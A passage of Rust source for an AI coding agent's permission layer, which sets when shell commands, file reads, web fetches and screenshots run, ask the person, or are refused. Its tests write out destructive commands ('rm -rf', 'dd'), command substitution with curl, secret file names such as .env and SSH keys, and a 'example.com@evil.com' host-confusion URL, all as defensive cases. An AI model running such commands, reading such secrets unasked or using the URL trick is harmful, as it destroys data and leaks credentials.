        tool: &str,
        kind: Kind,
        subject: &str,
        hook: Option<&str>,
        root: bool,
        one_asks: Option<&Ground>,
    ) -> Ruling {
        let ruling = self.rules_on(tool, kind, subject);
        match (&ruling.says, hook, one_asks) {
            (Decision::Run, h, Some(asks)) if h != Some("allow") => Ruling::ask(asks.clone()),
            (Decision::Run, ..) if root => Ruling::ask(Ground::Root),
            // A hook may be the project's, and a screen can show anything: the person's own word is asked for.
            (Decision::Ask, Some("allow"), _) if !root && tool != ca_tools::screen::NAME => {
                self.unless_held(tool, subject, Ruling::run(Ground::HookAllows))
            }
            (Decision::Run, Some("ask"), _) => Ruling::ask(Ground::HookAsks),
            _ => ruling,
        }
    }

    /// [`Policy::decide`] for a call the person is being asked about, which does not run unasked.
    pub(crate) fn ruled(&self, tool: &str, kind: Kind, subject: &str) -> Ruling {
        let written = self.decide_with(tool, kind, subject, true);
        match self.copy_of.as_ref().and_then(|c| c.in_the_folder(subject)) {
            Some(there) => {
                let judged = self.decide_with(tool, kind, &there, true);
                // A read runs unless something holds it, and the path in the folder may lead elsewhere than the
                // copy's, or nowhere: only the person's word about that very file lets one pass that asks here.
                let let_pass = !runs_its_subject(tool)
                    && (kind != Kind::Read
                        || ca_tools::text::holds_secrets(&there)
                        || self.rules.allow.iter().any(|r| r.matches_all(tool, &there)));
                copy::both(let_pass, written, judged)
            }
            None => written,
        }
    }

    /// The word of the person's that lets a call run without a question: an allow rule, else (`always`) an "always".
    fn said_before(
        &self,
        tool: &str,
        kind: Kind,
        subject: &str,
        file: Option<&TheFile>,
        always: bool,
    ) -> Option<Ground> {
        if let Some(r) = self.rule_allowing(tool, subject, file) {
            return Some(Ground::AllowRule(r.written()));
        }
        (always && self.always_key(tool, kind, subject).is_some_and(|k| self.always.read().is_ok_and(|a| a.holds(&k))))
            .then_some(Ground::Always)
    }

    /// [`Policy::decide`], or what it would say had the person said no "always" (`always`: false).
    fn decide_with(&self, tool: &str, kind: Kind, subject: &str, always: bool) -> Ruling {
        // Before every rule, mode and "always": a tool outside the run's tool list is never called.
        if let Some(list) = &self.only_tools
            && !tool_listed(list, tool)
        {
            let shown = if list.is_empty() { "none".to_string() } else { list.join(", ") };
            return Ruling::refuse(
                Ground::ToolList,
                format!(
                    "{tool} is not one of the tools this run may use (its tool list: {shown}). Do the work with those, or say what could not be done: nobody is here to widen the list."
                ),
            );
        }
        let reach = OnceCell::new();
        let file = self.file_as_it_is(tool, subject);
        // A command run under the debugger, or a test run many times, is a command: what refuses it to the shell
        // refuses it there. A file is refused by the path the call wrote and by the one it is.
        let refuses = |r: &&Rule| {
            r.matches(tool, subject, &reach)
                || file.as_ref().is_some_and(|f| f.named_by(r, tool))
                || (runs_commands(tool) && !runs_its_subject(tool) && r.matches("run_shell", subject, &reach))
        };
        if let Some((rules, why)) = self.not_now.as_deref()
            && rules.iter().any(|r| refuses(&r))
        {
            return Ruling::refuse(Ground::NotNow, *why);
        }
        if let Some(r) = self.rules.deny.iter().find(refuses) {
            let shown = r.written();
            let why = if r.pattern.is_some() && reach.get().is_some_and(reach::Reach::too_deep) {
                format!(
                    "a kept rule refuses it ({shown}): the command is nested too deep to see what it runs. Write it plainly"
                )
            } else {
                format!("a kept rule refuses it ({shown}): find another way, or ask the person to change the rule")
            };
            return Ruling::refuse(Ground::DenyRule(shown), why);
        }
        // It runs the command it is given: what holds for that command in the shell holds for it here, and a rule or
        // an approval of its own can let it pass where the shell would ask.
        if tool == ca_tools::profile::NAME {
            use crate::tool_settings::Approval;
            let own = self.approvals.get(tool);
            let passes = match own {
                Some(Approval::Allow) => Some(Ground::SetToAllow),
                Some(Approval::Ask) => None,
                None => self.said_before(tool, kind, subject, file.as_ref(), false),
            };
            let as_command = self.decide_with("run_shell", kind, subject, always);
            return match (&as_command.says, passes) {
                (Decision::Run, _) if own == Some(&Approval::Ask) => Ruling::ask(Ground::SetToAsk),
                (Decision::Ask, Some(ground)) if !elevated(tool, subject) => Ruling::run(ground),
                _ => as_command,
            };
        }
        let mode = self.mode();
        // A screen can show anything: the person is asked each time, whatever the mode, and in plan mode too, since it
        // changes nothing. Only a rule of their own lets it run, or yolo; no tool set to Allow, and no "always".
        if tool == ca_tools::screen::NAME {
            if self.approvals.get(tool) == Some(&crate::tool_settings::Approval::Ask) {
                return Ruling::ask(Ground::SetToAsk);
            }
            // One that names it: whoever wrote `*` need not have thought of their screen.
            let named = |r: &&Rule| r.tool == tool && r.matches_all(tool, subject);
            if let Some(rule) = self.rules.allow.iter().find(named) {
                return Ruling::run(Ground::AllowRule(rule.written()));
            }
            return if mode == Mode::Yolo { Ruling::run(Ground::Mode(mode)) } else { Ruling::ask(Ground::EachTime) };
        }
        let safe = self.safe(tool, subject);
        // A safe run changes nothing a plan would: it writes only its scratch folder, and reaches no network.
        if mode == Mode::Plan && kind != Kind::Read && !safe {
            return Ruling::refuse(
                Ground::PlanMode,
                "plan mode: nothing is changed until the plan is approved. Read with grep/read_file, then call plan.",
            );
        }
        // Stopping a command the person may be relying on asks every time, in every mode.
        if tool == "stop_command" {
            return Ruling::ask(Ground::EachTime);
        }
        // A command run as root asks every time: no tool set to Allow, mode, kept rule or "always" passes it.
        if elevated(tool, subject) {
            return Ruling::ask(Ground::Root);
        }
        match self.approvals.get(tool) {
            Some(crate::tool_settings::Approval::Ask) => return Ruling::ask(Ground::SetToAsk),
            Some(crate::tool_settings::Approval::Allow) if kind != Kind::Read => {
                return Ruling::run(Ground::SetToAllow);
            }
            _ => {}
        }
        // A file that holds secrets is read only with the person's word: what is read goes to the model and into the
        // session.
        let secret = self.secret_read(tool, subject);
        if secret && mode != Mode::Yolo {
            if self.approvals.get(tool) == Some(&crate::tool_settings::Approval::Allow) {
                return Ruling::run(Ground::SetToAllow);
            }
            // An "always" for the file holds here also where the question is what holds without one (`always`: false).
            return self
                .said_before(tool, kind, subject, file.as_ref(), true)
                .map_or(Ruling::ask(Ground::SecretFile), Ruling::run);
        }
        if kind == Kind::Read {
            return Ruling::run(if secret { Ground::Mode(mode) } else { Ground::ReadOnly });
        }
        if mode == Mode::Yolo {
            return Ruling::run(Ground::Mode(mode));
        }
        if let Some(said) = self.said_before(tool, kind, subject, file.as_ref(), always) {
            return Ruling::run(said);
        }
        match (mode, kind) {
            (Mode::AutoEdit, Kind::Edit) => Ruling::run(Ground::Mode(mode)),
            (Mode::AutoEdit | Mode::Plan, _) if safe => Ruling::run(Ground::SafeCode),
            _ => Ruling::ask(Ground::Mode(mode)),
        }
    }

    /// "Always", for this session: every file edit; a plain command of one part by its first two words, its
    /// program and subcommand (`npm test …`), or as it is, where later words decide what runs
    /// ([`reach::later_words_decide`]: `find`, `env`, `python -c`); a browser call by its tool and its page's site. Nothing is kept for a call [`Policy::always_text`] offers none.
    pub fn remember(&self, tool: &str, kind: Kind, subject: &str) {
        if let Some(k) = self.always_key(tool, kind, subject)
            && let Ok(mut a) = self.always.write()
        {
            a.say(k);
        }
    }

    /// What "always" would spare the person, in the words of the question: "Always for this session: no more
    /// questions about file edits."; `None` for a call that asks every time: stopping a command, a picture of the screen, a command that is
    /// not one plain part (a chain, a substitution, a redirect, `sh -c`) or is nested too deep, a full `run_code` outside a sandbox with
    /// no network (a safe one where safe runs are not contained), and a safe one while a kept rule keeps files from
    /// being read.
    pub fn always_text(&self, tool: &str, kind: Kind, subject: &str) -> Option<String> {
        let tool = if tool == ca_tools::profile::NAME { "run_shell" } else { tool };
        self.always_key(tool, kind, subject)?;
        let what = match kind {
            Kind::Edit => "about file edits".to_string(),
            Kind::Shell if tool == "run_shell" => {
                let how = match waits(subject) {
                    (true, _, _) => " with no time limit",
                    (_, true, _) => " in the background",
                    _ => "",
                };
                let command = waits(subject).2.trim();
                if reach::later_words_decide(command) {
                    format!("for exactly this command: \"{command}\"{how}")
                } else {
                    format!("for commands that start with \"{}\"{how}", first_words(subject))
                }
            }
            _ if self.secret_read(tool, subject) => format!("about reading {subject}"),
            _ if self.safe(tool, subject) => format!("for {tool} in safe mode"),
            _ if tool == ca_tools::web::NAME => format!("for {tool} on {subject}"),
            _ => match ca_tools::browser::site(subject) {
                Some(site) if tool.starts_with("browser_") => format!("for {tool} on {site}"),
                _ => format!("for {tool}"),
            },
        };
        Some(format!("Always for this session: no more questions {what}."))
    }

    fn always_key(&self, tool: &str, kind: Kind, subject: &str) -> Option<String> {
        let tool = if tool == ca_tools::profile::NAME { "run_shell" } else { tool };
        match (tool, kind) {
            ("stop_command" | ca_tools::screen::NAME, _) => None,
            // The question is about this one command: an "always" for the tool would let any other run.
            (crate::debugger::NAME | ca_tools::flaky::NAME, _) => None,
            // Root is asked about every time.
            _ if elevated(tool, subject) => None,
            // For this file alone.
            _ if self.secret_read(tool, subject) => Some(format!("{tool}:{subject}")),
            (_, Kind::Edit) => Some("edit".into()),
            // How it waits stays in the key: "always" for one way of waiting does not cover another.
            ("run_shell", Kind::Shell) => {
                let command = waits(subject).2;
                let s = scan(command);
                if !s.plain || s.parts.len() != 1 || reach::reach(command).too_deep() {
                    return None;
                }
                let how = &subject[..subject.len() - command.len()];
                if !reach::later_words_decide(command) {
                    return Some(format!("run_shell:{how}{}", first_words(subject)));
                }
                // Said of the command as it is, which the question then shows whole: not offered for one too long.
                let command = command.trim();
                (command.chars().count() <= reach::SHOWN_WHOLE).then(|| format!("run_shell exactly:{how}{command}"))
            }
            // Safe runs apart where they are contained: an "always" for them never covers a full run.
            ("run_code", _) if self.safe(tool, subject) => Some("run_code:safe".into()),
            // A safe run that a rule keeping files from being read makes ask has no "always", in a closed sandbox
            // too: none it was given covers a full run, nor one a full run was given it.
            ("run_code", _) if subject.starts_with(crate::code_mode::SAFE_MARK) && self.rules.denies_reads() => None,
            ("run_code", _) if !self.contained => None,
            // A browser call by its site, as its question is per address: none for what is no web address.
            _ if tool.starts_with("browser_") => ca_tools::browser::site(subject).map(|s| format!("{tool}:{s}")),
            // A fetch by its host, as its question is per host: "always" for one site does not cover another.
            _ if tool == ca_tools::web::NAME => Some(format!("{tool}:{subject}")),
            _ => Some(tool.to_string()),
        }
    }
}

/// A command's first two words, past how it waits.
fn first_words(subject: &str) -> String {
    let (_, _, command) = waits(subject);
    command.split_whitespace().take(2).collect::<Vec<_>>().join(" ")
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn a_command_debugged_or_repeated_is_held_to_the_shells_rules_and_asked_about_each_time() {
        let rules = Rules::from_setting(&json!({"deny": ["run_shell(./danger*)"]}));
        let p = |mode| Policy::new(mode, rules.clone());
        for tool in ["debug_test", "flaky_test"] {
            let ask = |p: &Policy, c: &str| p.decide(tool, Kind::Shell, c);
            assert!(matches!(ask(&p(Mode::Yolo), "./danger --all"), Decision::Refuse(_)));
            assert!(matches!(ask(&p(Mode::Yolo), "pytest a.py; ./danger"), Decision::Refuse(_)));
            assert_eq!(ask(&p(Mode::Yolo), "pytest a.py"), Decision::Run);
            assert_eq!(ask(&p(Mode::Yolo), "sudo ./x"), Decision::Ask, "as root it asks in every mode");
            let one = p(Mode::Ask);
            assert_eq!(one.always_text(tool, Kind::Shell, "pytest a.py"), None);
            one.remember(tool, Kind::Shell, "pytest a.py");
            assert_eq!(ask(&one, "./other"), Decision::Ask);
        }
    }

    #[tokio::test]
    async fn every_tool_that_runs_a_command_has_its_risk_read() {
        struct Reads;
        #[async_trait::async_trait]
        impl CommandCheck for Reads {
            async fn check(&self, command: &str) -> Option<Risk> {
                assert_eq!(command, "make x");
                Some(Risk::default())
            }
        }
        let mut p = Policy::new(Mode::Yolo, Rules::default());
        p.laya = Some(Laya(Arc::new(Reads)));
        for tool in ["run_shell", "profile", "debug_test", "flaky_test"] {
            assert!(p.risk(tool, "make x").await.is_some(), "{tool}");
        }
        assert!(p.risk("grep", "make x").await.is_none());
    }

    #[test]
    fn a_profiled_command_is_held_to_what_holds_for_it_in_the_shell() {
        let rules = json!({"allow": ["run_shell(npm test*)"], "deny": ["run_shell(rm *)"]});
        let mut p = Policy::new(Mode::Ask, Rules::from_setting(&rules));
        let decide = |p: &Policy, c: &str| p.decide("profile", Kind::Shell, c);
        assert_eq!(decide(&p, "npm test"), Decision::Run);
        assert_eq!(decide(&p, "make"), Decision::Ask);
        assert!(matches!(decide(&p, "npm test; rm -rf b"), Decision::Refuse(_)));
        p.remember("profile", Kind::Shell, "make all");
        assert_eq!(decide(&p, "make all"), Decision::Run);
        assert_eq!(decide(&p, "cargo bench"), Decision::Ask);
        p.rules.allow("profile(cargo *)");
        assert_eq!(decide(&p, "cargo bench"), Decision::Run);
        // Its own rules are read as the shell's are: part by part.
        assert_eq!(decide(&p, "cargo bench; curl x"), Decision::Ask);
        assert_eq!(decide(&p, "cargo bench; $(curl x)"), Decision::Ask);
        p.rules.deny("profile(dd *)");
        assert!(matches!(decide(&p, "make all; dd if=a of=b"), Decision::Refuse(_)));
        p.rules.deny("profile");
        assert!(matches!(decide(&p, "make all"), Decision::Refuse(_)));
        let yolo = Policy::new(Mode::Yolo, Rules::from_setting(&rules));
        assert_eq!(decide(&yolo, "make"), Decision::Run);
        assert_eq!(decide(&yolo, "sudo make"), Decision::Ask);
        assert!(matches!(decide(&yolo, "rm -rf b"), Decision::Refuse(_)));
        // The second of two compared is seen whatever the first ends with.
        use ca_tools::Tool;
        let tool = ca_tools::profile::Profiler::new(std::path::Path::new("data"));
        for first in ["true", "echo \\", "echo ^", "echo `", "true #", "cat <<E"] {
            let both = |b: &str| tool.subject(&json!({"command": first, "compare_with": b}));
            assert!(matches!(decide(&yolo, &both("rm -rf b")), Decision::Refuse(_)), "{first}");
            assert_eq!(decide(&yolo, &both("sudo make")), Decision::Ask, "{first}");
        }
        let plan = Policy::new(Mode::Plan, Rules::default());
        assert!(matches!(decide(&plan, "make"), Decision::Refuse(_)));
    }

    #[test]
    fn a_file_that_may_hold_secrets_is_read_only_with_the_persons_word() {
        let p = |mode| Policy::new(mode, Rules::default());
        let read = |p: &Policy, f: &str| p.decide("read_file", Kind::Read, f);
        for mode in [Mode::Ask, Mode::AutoEdit, Mode::Plan] {
            for f in [".env", "app/.env.local", "app\\.env", "prod.env", "keys/server.pem", "id_ed25519", ".netrc"]
                .into_iter()
                .chain(["distribution.env", "distributed.env", "template-service.env"])
            {
                assert_eq!(read(&p(mode), f), Decision::Ask, "{mode:?} {f}");
            }
            for f in [".env.example", "env.sample.env", "id_rsa.pub", "app/secrets.py", "aws_credentials.ts", "a.txt"]
                .into_iter()
                .chain([".env.example.local", ".env.defaults", ".env.tpl"])
            {
                assert_eq!(read(&p(mode), f), Decision::Run, "{mode:?} {f}");
            }
        }
        assert_eq!(read(&p(Mode::Yolo), ".env"), Decision::Run);
        let allowed = Policy::new(Mode::Ask, Rules::from_setting(&json!({"allow": ["read_file(*.env)"]})));
        assert_eq!(read(&allowed, "app/.env"), Decision::Run);
        assert_eq!(read(&allowed, "id_rsa"), Decision::Ask);
        // "Always" is for that file alone, and says so.
        let ask = p(Mode::Ask);
        let said = ask.always_text("read_file", Kind::Read, ".env").expect("offered");
        assert!(said.contains(".env") && !said.contains("for read_file"), "{said}");
        ask.remember("read_file", Kind::Read, ".env");
        assert_eq!(read(&ask, ".env"), Decision::Run);
        assert_eq!(read(&ask, "id_rsa"), Decision::Ask);
        let denied = Policy::new(Mode::Yolo, Rules::from_setting(&json!({"deny": ["read_file(.env*)"]})));
        assert!(matches!(read(&denied, ".env"), Decision::Refuse(_)));
    }

    #[test]
    fn a_secret_file_is_known_however_its_path_is_written_or_linked() {
        let ask = Policy::new(Mode::Ask, Rules::default());
        for f in [".env/", ".env/.", ".env/x/..", "k/server.pem.", ".netrc.", ".env ", "prod.env::$DATA", "id_rsa.bak"]
        {
            assert_eq!(ask.decide("read_file", Kind::Read, f), Decision::Ask, "{f:?}");
        }
        for f in [".env.defaults", ".env.tpl", "id_rsa_test.go", "id_ed25519.rs", ".env.example.", ".env/.."] {
            assert_eq!(ask.decide("read_file", Kind::Read, f), Decision::Run, "{f:?}");
        }
        #[cfg(unix)]
        {
            let d = tempfile::tempdir().expect("dir");
            std::fs::write(d.path().join(".env"), "x").expect("write");
            std::os::unix::fs::symlink(".env", d.path().join("settings.txt")).expect("link");
            let mut p = Policy::new(Mode::Ask, Rules::default());
            p.look_in(Arc::new(ca_workspace::Workspace::open(d.path(), &[]).expect("workspace")));
            assert_eq!(p.decide("read_file", Kind::Read, "settings.txt"), Decision::Ask);
        }
    }

    #[test]
    fn plan_mode_has_a_note_of_its_own_and_a_refusal_that_names_the_plan_tool() {
        let note = Mode::Plan.allows();
        assert!(note.contains("plan") && note.contains("grep") && note.contains("explore"), "{note}");
        assert!((300..=520).contains(&note.len()), "{} B: {note}", note.len());
        assert_eq!(Mode::Ask.allows(), "file edits and commands ask the person first");
        assert_eq!(Mode::AutoEdit.allows(), "file edits run without asking; commands ask the person first");
        assert_eq!(Mode::Yolo.allows(), "file edits and commands run without asking");
        let Decision::Refuse(why) = Policy::new(Mode::Plan, Rules::default()).decide("edit_file", Kind::Edit, "a")
        else {
            panic!("a write is refused in plan mode");
        };
        assert_eq!(
            why,
            "plan mode: nothing is changed until the plan is approved. Read with grep/read_file, then call plan."
        );
    }

    #[test]
    fn modes_say_what_asks() {
        let p = |m| Policy::new(m, Rules::default());
        assert_eq!(p(Mode::Ask).decide("read_file", Kind::Read, "a"), Decision::Run);
        assert_eq!(p(Mode::Ask).decide("edit_file", Kind::Edit, "a"), Decision::Ask);
        assert_eq!(p(Mode::AutoEdit).decide("edit_file", Kind::Edit, "a"), Decision::Run);
        assert_eq!(p(Mode::AutoEdit).decide("run_shell", Kind::Shell, "ls"), Decision::Ask);
        assert!(matches!(p(Mode::Plan).decide("edit_file", Kind::Edit, "a"), Decision::Refuse(_)));
        assert_eq!(p(Mode::Yolo).decide("run_shell", Kind::Shell, "rm -rf x"), Decision::Run);
    }

    #[test]
    fn rules_deny_in_every_mode_and_match_command_parts() {
        let rules = Rules::from_setting(
            &json!({"allow": ["run_shell(npm test*)"], "deny": ["run_shell(rm *)", "read_file(.env*)"]}),
        );
        let p = Policy::new(Mode::Yolo, rules.clone());
        assert!(matches!(p.decide("run_shell", Kind::Shell, "make && rm -rf build"), Decision::Refuse(_)));
        // A test command run many times is held to what is refused of commands.
        let mut held = p.clone();
        held.rules.deny("run_shell(make *)");
        assert!(matches!(held.decide("flaky_test", Kind::Shell, "make test"), Decision::Refuse(_)));
        assert_eq!(held.decide("flaky_test", Kind::Shell, "cargo test"), Decision::Run);
        assert!(matches!(p.decide("read_file", Kind::Read, ".env.local"), Decision::Refuse(_)));
        let p = Policy::new(Mode::Ask, rules);
        assert_eq!(p.decide("run_shell", Kind::Shell, "npm test -- --watch=false"), Decision::Run);
        assert_eq!(p.decide("run_shell", Kind::Shell, "npm install"), Decision::Ask);
    }

    #[test]
    fn a_locked_mode_is_kept_by_every_way_of_setting_it_and_says_why() {
        let mut session = Policy::new(Mode::Yolo, Rules::default());
        session.follow(LiveMode::new(Mode::Yolo));
        session.lock_mode(Mode::Plan, "agent.mode is locked by the managed settings file /m.json.".into());
        let copy = session.clone();
        assert_eq!((session.mode(), copy.mode(), session.prompted()), (Mode::Plan, Mode::Plan, Mode::Plan));
        // The policy's own change (a plan's approval, /mode) and the live mode's (Shift+Tab, the pill) change nothing.
        session.set_mode(Mode::Yolo);
        assert!(!session.live().expect("live").set(Mode::Yolo));
        assert_eq!((session.mode(), copy.mode()), (Mode::Plan, Mode::Plan));
        assert!(matches!(copy.decide("write_file", Kind::Edit, "a"), Decision::Refuse(_)));
        assert!(session.mode_locked().is_some_and(|w| w.contains("/m.json")));
        assert!(session.live().expect("live").locked().is_some_and(|w| w.contains("/m.json")));
        // A session with no lock changes as before.
        let mut free = Policy::new(Mode::Ask, Rules::default());
        free.follow(LiveMode::new(Mode::Ask));
        free.set_mode(Mode::Yolo);
        assert_eq!((free.mode(), free.mode_locked()), (Mode::Yolo, None));
    }

    #[test]
    fn a_live_mode_holds_for_every_copy_at_once_and_a_forced_one_only_tightens() {
        let mut session = Policy::new(Mode::Ask, Rules::default());
        session.follow(LiveMode::new(Mode::Plan));
        assert_eq!(session.mode(), Mode::Ask, "following takes the session's mode");
        let copy = session.clone();
        let mut worker = session.clone();
        worker.force(Mode::AutoEdit);
        let mut research = session.clone();
        research.force(Mode::Plan);
        assert_eq!((copy.mode(), worker.mode(), research.mode()), (Mode::Ask, Mode::Ask, Mode::Plan));
        session.set_mode(Mode::Yolo);
        assert_eq!(copy.decide("run_shell", Kind::Shell, "ls"), Decision::Run, "a copy follows at once");
        assert_eq!(worker.mode(), Mode::AutoEdit, "a forced mode is never loosened");
        assert_eq!(research.mode(), Mode::Plan);
        session.live().expect("live").set(Mode::Plan);
        assert_eq!((session.mode(), copy.mode(), worker.mode()), (Mode::Plan, Mode::Plan, Mode::Plan));
        assert!(matches!(worker.decide("write_file", Kind::Edit, "a"), Decision::Refuse(_)), "stricter at once");
        // A forced copy setting its own mode leaves the session's alone.
        worker.set_mode(Mode::Yolo);
        assert_eq!((session.mode(), worker.mode()), (Mode::Plan, Mode::Plan));
        assert_eq!((session.prompted(), worker.prompted()), (Mode::Ask, Mode::AutoEdit));
        // Nor does it loosen its own forced mode, with the session in yolo.
        session.set_mode(Mode::Yolo);
        assert_eq!((session.mode(), worker.mode()), (Mode::Yolo, Mode::AutoEdit));
        worker.set_mode(Mode::Plan);
        assert_eq!((session.mode(), worker.mode()), (Mode::Yolo, Mode::Plan), "made stricter");
        assert_eq!(Mode::Ask.stricter(Mode::Yolo), Mode::Ask);
        assert_eq!(Mode::AutoEdit.stricter(Mode::Plan), Mode::Plan);
    }

    #[test]
    fn a_deny_rule_holds_for_commands_with_no_time_limit_too() {
        let rules = Rules::from_setting(&json!({"deny": ["run_shell(rm *)"]}));
        let p = Policy::new(Mode::Yolo, rules);
        assert!(matches!(
            p.decide("run_shell", Kind::Shell, "[no time limit] make && rm -rf build"),
            Decision::Refuse(_)
        ));
        assert!(matches!(p.decide("run_shell", Kind::Shell, "[in the background] rm -rf /tmp/x"), Decision::Refuse(_)));
        assert_eq!(p.decide("stop_command", Kind::Shell, "job 1"), Decision::Ask, "stopping asks even in yolo");
    }

    #[test]
    fn always_covers_a_commands_first_two_words() {
        let p = Policy::new(Mode::Ask, Rules::default());
        p.remember("run_shell", Kind::Shell, "npm test src/a");
        assert_eq!(p.decide("run_shell", Kind::Shell, "npm test src/b"), Decision::Run);
        assert_eq!(p.decide("run_shell", Kind::Shell, "npm publish"), Decision::Ask);
        p.remember("edit_file", Kind::Edit, "a.rs");
        assert_eq!(p.decide("write_file", Kind::Edit, "b.rs"), Decision::Run);
    }

    #[test]
    fn a_tools_own_approval_holds_whatever_the_mode() {
        use crate::tool_settings::Approval;
        let mut p = Policy::new(Mode::Yolo, Rules::default());
        p.approvals.insert("write_file".into(), Approval::Ask);
        assert_eq!(p.decide("write_file", Kind::Edit, "a.txt"), Decision::Ask, "ask holds in yolo");
        p.mode = Mode::Ask;
        p.approvals.insert("run_shell".into(), Approval::Allow);
        assert_eq!(p.decide("run_shell", Kind::Shell, "ls"), Decision::Run);
        p.approvals.insert("stop_command".into(), Approval::Allow);
        assert_eq!(p.decide("stop_command", Kind::Shell, "1"), Decision::Ask, "stopping a command asks every time");
        p.rules.deny("run_shell(rm *)");
        assert!(
            matches!(p.decide("run_shell", Kind::Shell, "rm -rf x"), Decision::Refuse(_)),
            "a deny rule still refuses"
        );
        p.mode = Mode::Plan;
        assert!(matches!(p.decide("run_shell", Kind::Shell, "ls"), Decision::Refuse(_)), "plan mode still refuses");
    }

    #[test]
    fn a_picture_of_the_screen_is_the_persons_word_each_time() {
        use crate::tool_settings::Approval;
        const TOOL: &str = ca_tools::screen::NAME;
        let decide = |p: &Policy, subject| p.decide(TOOL, Kind::Shell, subject);
        let ruled = |mode, rules| Policy::new(mode, Rules::from_setting(&rules));
        // Every mode asks but yolo, and plan too: it changes nothing.
        for mode in [Mode::Ask, Mode::AutoEdit, Mode::Plan] {
            let mut p = ruled(mode, json!({"allow": ["run_shell", "browser_*", "*", "screen*"]}));
            assert_eq!(decide(&p, "the whole screen"), Decision::Ask, "{mode:?}");
            // Neither an "always", nor the tool set to Allow, nor a hook spares the question.
            assert_eq!(p.always_text(TOOL, Kind::Shell, "the whole screen"), None);
            p.remember(TOOL, Kind::Shell, "the whole screen");
            p.approvals.insert(TOOL.into(), Approval::Allow);
            assert_eq!(decide(&p, "the whole screen"), Decision::Ask, "{mode:?}");
            let hooked = p.merged(TOOL, Kind::Shell, "the whole screen", Some("allow"), false, None);
            assert_eq!(hooked, Ruling::ask(Ground::EachTime), "{mode:?}");
        }
        assert_eq!(decide(&ruled(Mode::Yolo, json!({})), "the whole screen"), Decision::Run);
        // The person's own rule does, for all of it or for a part; a refusal comes before all.
        for mode in [Mode::Ask, Mode::Plan] {
            assert_eq!(decide(&ruled(mode, json!({"allow": [TOOL]})), "the whole screen"), Decision::Run);
        }
        let one = ruled(Mode::Ask, json!({"allow": ["screenshot(one window*)"]}));
        assert_eq!(
            (decide(&one, "one window, in 5 s"), decide(&one, "the whole screen")),
            (Decision::Run, Decision::Ask)
        );
        let none = ruled(Mode::Yolo, json!({"allow": [TOOL], "deny": [TOOL]}));
        assert!(matches!(decide(&none, "the whole screen"), Decision::Refuse(_)));
        let mut asked = ruled(Mode::Yolo, json!({"allow": [TOOL]}));
        asked.approvals.insert(TOOL.into(), Approval::Ask);
        assert_eq!(decide(&asked, "the whole screen"), Decision::Ask, "set to Ask by the person");
        // With nobody there yolo is no word of theirs; the rule is.
        let p = ruled(Mode::Yolo, json!({}));
        assert!(p.wants_a_person(TOOL, &Ground::Mode(Mode::Yolo), false));
        assert!(!p.wants_a_person(TOOL, &Ground::Mode(Mode::Yolo), true));
        assert!(!p.wants_a_person(TOOL, &Ground::AllowRule(TOOL.into()), false));
        assert!(!p.wants_a_person("run_shell", &Ground::Mode(Mode::Yolo), false));
    }

    #[test]
    fn sixty_percent_asks_even_in_yolo() {
        let p = Policy::new(Mode::Yolo, Rules::from_setting(&json!({"allow": ["run_shell(rm *)"]})));
        let risky = Risk { destructive: 0.6, outside: 0.1, network: 0.0 };
        let calm = Risk { destructive: 0.59, outside: 0.2, network: 0.03 };
        let run = p.decide("run_shell", Kind::Shell, "rm -rf ../x");
        assert_eq!(weigh(run.clone(), Some(&risky)), Decision::Ask);
        assert_eq!(weigh(run.clone(), Some(&calm)), Decision::Run);
        assert_eq!(weigh(run, None), Decision::Run, "no Laya: as before");
        let refused = Decision::Refuse("no".into());
        assert_eq!(weigh(refused.clone(), Some(&risky)), refused, "a refusal stays one");
        assert_eq!(weigh(Decision::Ask, Some(&calm)), Decision::Ask, "a question is never taken away");
    }

    #[test]
    fn laya_says_each_likelihood() {
        let r = Risk { destructive: 0.96, outside: 0.931, network: 0.03 };
        assert_eq!(r.line(), "Laya: destructive 96%, outside the workspace 93%, network 3%");
        assert!(r.asks());
        let r: Risk = serde_json::from_value(json!({"destructive": 0.1, "network": 0.7})).expect("a reading");
        assert!(r.asks());
    }

    #[test]
    fn always_says_what_it_spares_and_covers_one_way_of_waiting() {
        let p = Policy::new(Mode::Ask, Rules::default());
        p.remember("run_shell", Kind::Shell, "[no time limit] npm test");
        assert_eq!(p.decide("run_shell", Kind::Shell, "[no time limit] npm test -- a"), Decision::Run);
        assert_eq!(p.decide("run_shell", Kind::Shell, "npm test -- a"), Decision::Ask);
        assert_eq!(p.decide("run_shell", Kind::Shell, "[no time limit] cargo build"), Decision::Ask);
        assert_eq!(
            p.always_text("run_shell", Kind::Shell, "[in the background] npm run dev").as_deref(),
            Some(
                "Always for this session: no more questions for commands that start with \"npm run\" in the background."
            )
        );
        assert_eq!(
            p.always_text("run_shell", Kind::Shell, "npm test").as_deref(),
            Some("Always for this session: no more questions for commands that start with \"npm test\".")
        );
        assert_eq!(
            p.always_text("edit_file", Kind::Edit, "a.rs").as_deref(),
            Some("Always for this session: no more questions about file edits.")
        );
        assert_eq!(p.always_text("stop_command", Kind::Shell, "job 1"), None);
        assert_eq!(waits("[no time limit] make"), (true, false, "make"));
        assert_eq!(waits("[in the background] npm run dev"), (false, true, "npm run dev"));
        assert_eq!(title("run_shell", Kind::Shell), "Run this command?");
    }

    #[test]
    fn a_fetch_asks_by_default_and_is_ruled_by_its_host() {
        let rules = |v: serde_json::Value| Policy::new(Mode::Ask, Rules::from_setting(&v));
        let fetch = |p: &Policy, host: &str| p.decide("web_fetch", Kind::Shell, host);
        let p = rules(json!({}));
        assert_eq!(fetch(&p, "example.com"), Decision::Ask, "asks by default");
        assert_eq!(
            Policy::new(Mode::AutoEdit, Rules::default()).decide("web_fetch", Kind::Shell, "example.com"),
            Decision::Ask
        );
        assert!(matches!(
            Policy::new(Mode::Plan, Rules::default()).decide("web_fetch", Kind::Shell, "example.com"),
            Decision::Refuse(_)
        ));
        // An allow rule by domain: the host and its subdomains, no other.
        let p = rules(json!({"allow": ["web_fetch(domain:example.com)"]}));
        assert_eq!(fetch(&p, "example.com"), Decision::Run);
        assert_eq!(fetch(&p, "docs.example.com"), Decision::Run);
        assert_eq!(fetch(&p, "EXAMPLE.com."), Decision::Run);
        for other in ["evil.com", "notexample.com", "example.com.evil.com", "example.org", "localhost"] {
            assert_eq!(fetch(&p, other), Decision::Ask, "{other}");
        }
        // The subject is the parsed host, so a user part in the address does not pass for the rule's site.
        let t = ca_tools::web::tool(std::sync::Arc::new(NoNet));
        assert_eq!(fetch(&p, &t.subject(&json!({"url": "http://example.com@evil.com/"}))), Decision::Ask);
        // A deny rule wins over an allow, in every mode, for the host and its subdomains.
        for mode in [Mode::Ask, Mode::AutoEdit, Mode::Yolo] {
            let p = Policy::new(
